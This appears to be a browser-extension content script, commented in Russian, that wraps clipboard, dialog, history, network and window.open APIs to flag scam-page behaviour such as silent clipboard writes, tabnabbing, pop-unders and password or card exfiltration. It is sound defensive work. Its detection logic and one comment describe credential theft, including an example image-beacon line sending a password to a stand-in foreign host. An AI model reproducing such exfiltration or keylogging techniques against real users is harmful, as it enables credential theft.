// Наблюдатель за поведением скриптов страницы. Работает в мире самой страницы (world: MAIN) с самого
// начала загрузки и оборачивает несколько функций браузера, которыми пользуются мошеннические сайты.
// Ничего не запрещает и не меняет: только отмечает факт вызова. Коды складываются в атрибут
// data-pg-beh у <html>, оттуда их читает pageinfo.js и отправляет локальному сервису.
//   clip_read_silent   чтение буфера обмена без действия пользователя
//   clip_write_silent  запись в буфер без действия пользователя (подмена реквизитов, ClickFix)
//   clip_hijack_copy   подмена текста в момент копирования
//   keyboard_lock      блокировка клавиатуры или захват указателя (страницы «техподдержки»)
//   dialog_loop        три и более окна alert/confirm/prompt за 10 секунд
//   history_trap       накрутка истории, чтобы кнопка «Назад» не работала
//   notif_onload       запрос уведомлений без действия пользователя
//   popup_on_click     новое окно на чужой сайт при нажатии в произвольном месте страницы
(() => {
  if (window.top !== window || window.__pgWatch) return;
  window.__pgWatch = true;
  const seen = new Set();
  const root = document.documentElement;
  const flag = (code) => {
    if (seen.has(code)) return;
    seen.add(code);
    try { root.setAttribute("data-pg-beh", [...seen].join(",")); } catch (e) {}
  };
  // «действие пользователя»: нажатие или клавиша только что (флаг браузера)
  const active = () => { try { return !!(navigator.userActivation && navigator.userActivation.isActive); } catch (e) { return true; } };
  let interacted = false;                      // пользователь вообще что-то делал на странице
  for (const ev of ["pointerdown", "keydown"]) addEventListener(ev, () => { interacted = true; }, { capture: true, passive: true });

  const wrap = (obj, name, before) => {
    try {
      const orig = obj && obj[name];
      if (typeof orig !== "function") return;
      const w = function (...args) { try { before.apply(this, args); } catch (e) {} return orig.apply(this, args); };
      try { Object.defineProperty(w, "name", { value: name }); w.toString = () => orig.toString(); } catch (e) {}
      obj[name] = w;
    } catch (e) {}
  };

  // --- буфер обмена
  if (navigator.clipboard) {
    const C = Object.getPrototypeOf(navigator.clipboard);
    wrap(C, "readText", () => { if (!active()) flag("clip_read_silent"); });
    wrap(C, "read", () => { if (!active()) flag("clip_read_silent"); });
    wrap(C, "writeText", () => { if (!active()) flag("clip_write_silent"); else root.setAttribute("data-pg-clipw", "1"); });
    wrap(C, "write", () => { if (!active()) flag("clip_write_silent"); else root.setAttribute("data-pg-clipw", "1"); });
  }
  wrap(Document.prototype, "execCommand", (cmd) => {
    const c = String(cmd).toLowerCase();
    if (c === "paste" && !active()) flag("clip_read_silent");
    if (c === "copy") { if (!active()) flag("clip_write_silent"); else root.setAttribute("data-pg-clipw", "1"); }
  });
  // подмена при копировании: обработчик copy записывает в буфер не то, что выделено
  if (window.DataTransfer) {
    wrap(DataTransfer.prototype, "setData", function (type, value) {
      const ev = window.event;
      if (!ev || ev.type !== "copy" || !/text/i.test(String(type))) return;
      const sel = String(getSelection ? getSelection() : "").trim();
      const v = String(value || "").trim();
      // добавка «Источник: …» к копируемому тексту обычна для новостных сайтов; подменой считаем полную замену
      if (sel.length >= 8 && v.length >= 8 && !v.includes(sel.slice(0, 20)) && !sel.includes(v.slice(0, 20))) flag("clip_hijack_copy");
    });
  }

  // --- захват клавиатуры и мыши
  try { if (navigator.keyboard) wrap(Object.getPrototypeOf(navigator.keyboard), "lock", () => flag("keyboard_lock")); } catch (e) {}
  wrap(Element.prototype, "requestPointerLock", function () { if (this === root || this === document.body) flag("keyboard_lock"); });

  // --- лавина окон
  let dialogs = [];
  for (const fn of ["alert", "confirm", "prompt"]) {
    wrap(window, fn, () => {
      const now = Date.now();
      dialogs = dialogs.filter((t) => now - t < 10000);
      dialogs.push(now);
      if (dialogs.length >= 3) flag("dialog_loop");
    });
  }

  // --- ловушка «Назад»
  let pushes = [];
  wrap(History.prototype, "pushState", () => {
    if (interacted) return;                   // одностраничные сайты меняют историю после нажатий
    const now = Date.now();
    pushes = pushes.filter((t) => now - t < 3000);
    pushes.push(now);
    if (pushes.length >= 8) flag("history_trap");
  });

  // --- уведомления
  if (window.Notification) wrap(Notification, "requestPermission", () => { flag(active() ? "notif_req" : "notif_onload"); });
  // пункт 13: подписка на push-уведомления без действия пользователя
  try { if (window.PushManager) wrap(PushManager.prototype, "subscribe", () => { if (!active()) flag("push_silent"); }); } catch (e) {}

  // --- пункт 13: подмена вкладки (tabnabbing). Пока вы на другой вкладке, страница меняет заголовок и значок,
  // чтобы, вернувшись, вы приняли её за страницу входа почты или банка.
  let hiddenTitle = null, hiddenIcon = null;
  const iconOf = () => { const l = document.querySelector('link[rel~="icon" i]'); return l ? l.href : ""; };
  document.addEventListener("visibilitychange", () => {
    if (document.hidden) { hiddenTitle = document.title; hiddenIcon = iconOf(); return; }
    if (hiddenTitle === null) return;
    const changed = document.title !== hiddenTitle && iconOf() !== hiddenIcon;
    const login = document.querySelector('input[type="password"]');
    if (changed && login) flag("tab_disguise");
    hiddenTitle = hiddenIcon = null;
  }, true);

  // --- пункт 9 (версия 1.10): скрипт отправляет пароль или номер карты.
  // Значения полей не сохраняются и никуда не передаются: в атрибут попадают только коды и имя сайта-получателя.
  //   cred_sent_typing   пароль/карта ушли запросом ещё до нажатия «Войти» (перехват во время ввода)
  //   cred_sent_foreign  пароль/карта ушли скриптом на другой сайт
  //   cred_keylog        запрос прямо в обработчике нажатия клавиши в поле пароля
  const baseOf = (h) => String(h || "").replace(/^www\./, "").split(".").slice(-2).join(".");
  const myBase = baseOf(location.hostname);
  let lastAct = 0;
  const act = () => { lastAct = Date.now(); };
  addEventListener("submit", act, true);
  addEventListener("click", (e) => { const t = e.target; if (t && t.closest && t.closest("button, input[type=submit], input[type=button], [role=button], a")) act(); }, true);
  addEventListener("keydown", (e) => { if (e.key === "Enter") act(); }, true);
  const recent = [];                           // последние значения полей пароля и карты (только в памяти страницы)
  const isSecret = (el) => el && el.tagName === "INPUT" && (el.type === "password" ||
    /cc-number|card.?num|cardnumber/i.test((el.getAttribute("autocomplete") || "") + " " + (el.name || "") + " " + (el.id || "")));
  addEventListener("input", (e) => {
    const el = e.target;
    if (!isSecret(el)) return;
    const v = String(el.value || "").replace(el.type === "password" ? /^$/ : /\s+/g, "");
    if (v.length >= 4 && !recent.includes(v)) { recent.push(v); if (recent.length > 30) recent.shift(); }
  }, true);
  const exfilHosts = new Set();
  const textOf = (b) => {
    try {
      if (b == null) return "";
      if (typeof b === "string") return b.slice(0, 200000);
      if (b instanceof URLSearchParams) return b.toString();
      if (window.FormData && b instanceof FormData) { let s = ""; for (const [k, v] of b.entries()) if (typeof v === "string") s += k + "=" + v + "&"; return s; }
    } catch (e) {}
    return "";
  };
  const enc = (v) => { const out = [v]; try { out.push(encodeURIComponent(v)); } catch (e) {} try { out.push(btoa(unescape(encodeURIComponent(v)))); } catch (e) {} return out; };
  const inspect = (url, body) => {
    if (!recent.length) return;
    let host = "";
    try { host = new URL(String(url), location.href).hostname; } catch (e) { return; }
    const ev = window.event;
    if (ev && /^key|^input$/.test(ev.type) && isSecret(ev.target)) flag("cred_keylog");
    const s = String(url) + "\n" + textOf(body);
    const hit = recent.some((v) => enc(v).some((x) => x.length >= 4 && s.includes(x)));
    if (!hit) return;
    if (Date.now() - lastAct > 2000) flag("cred_sent_typing");
    if (baseOf(host) !== myBase && !exfilHosts.has(baseOf(host))) {
      exfilHosts.add(baseOf(host));
      try { root.setAttribute("data-pg-exfil", [...exfilHosts].slice(0, 5).join(",")); } catch (e) {}
      flag("cred_sent_foreign");
    }
  };
  wrap(window, "fetch", (input, init) => inspect(input && input.url ? input.url : input, init && init.body));
  wrap(navigator, "sendBeacon", (url, data) => inspect(url, data));
  if (window.XMLHttpRequest) {
    wrap(XMLHttpRequest.prototype, "open", function (m, url) { this.__pgUrl = url; });
    wrap(XMLHttpRequest.prototype, "send", function (body) { inspect(this.__pgUrl || "", body); });
  }
  if (window.WebSocket) wrap(WebSocket.prototype, "send", function (data) { inspect(this.url || "", data); });
  try {   // картинка-«маячок»: new Image().src = "https://чужой/?p=" + пароль
    const d = Object.getOwnPropertyDescriptor(HTMLImageElement.prototype, "src");
    if (d && d.set) Object.defineProperty(HTMLImageElement.prototype, "src", { ...d, set(v) { try { inspect(v, ""); } catch (e) {} return d.set.call(this, v); } });
  } catch (e) {}

  // --- кнопка «Войти через …», которая открывает окно не того сайта (пункт 9)
  const OAUTH_BTN = /(войти|вход|продолжить|sign ?in|log ?in|continue)\s+(через|с помощью|с|with|using|via)\s+(google|гугл|vk|вконтакте|яндекс|yandex|mail\.?ru|госуслуг|сбер|т-?банк|apple|facebook|microsoft|telegram)/i;
  const oauthOpen = [];

  // --- пункт 15 (версия 1.11): лавина окон и pop-under
  //   popup_storm  три и больше новых окон за 15 секунд
  //   popunder     сразу после открытия окна страница возвращает фокус себе (реклама прячется позади)
  let opens = [];
  let lastOpen = 0;
  wrap(window, "open", () => {
    const now = Date.now();
    opens = opens.filter((t) => now - t < 15000);
    opens.push(now);
    lastOpen = now;
    if (opens.length >= 3) flag("popup_storm");
  });
  wrap(window, "focus", function () { if (this === window && Date.now() - lastOpen < 1500) flag("popunder"); });

  // --- новое окно при нажатии в произвольном месте
  wrap(window, "open", (url) => {
    const ev = window.event;
    if (!ev || ev.type !== "click" || !url) return;
    const t = ev.target;
    try {
      const b = t && t.closest && t.closest("a, button, [role=button], div, span");
      const m = b && OAUTH_BTN.exec(((b.innerText || "") + " " + (b.getAttribute("aria-label") || "")).slice(0, 80));
      if (m && oauthOpen.length < 3) {
        oauthOpen.push(m[3].toLowerCase() + "|" + new URL(String(url), location.href).href.slice(0, 300));
        root.setAttribute("data-pg-oauthpop", oauthOpen.join("\n"));
      }
    } catch (e) {}
    if (t && t.closest && t.closest("a, button, input, [role=button], [onclick]")) return;   // нажали на кнопку или ссылку
    try {
      const h = new URL(String(url), location.href).hostname.split(".").slice(-2).join(".");
      if (h && h !== location.hostname.split(".").slice(-2).join(".")) flag("popup_on_click");
    } catch (e) {}
  });
})();
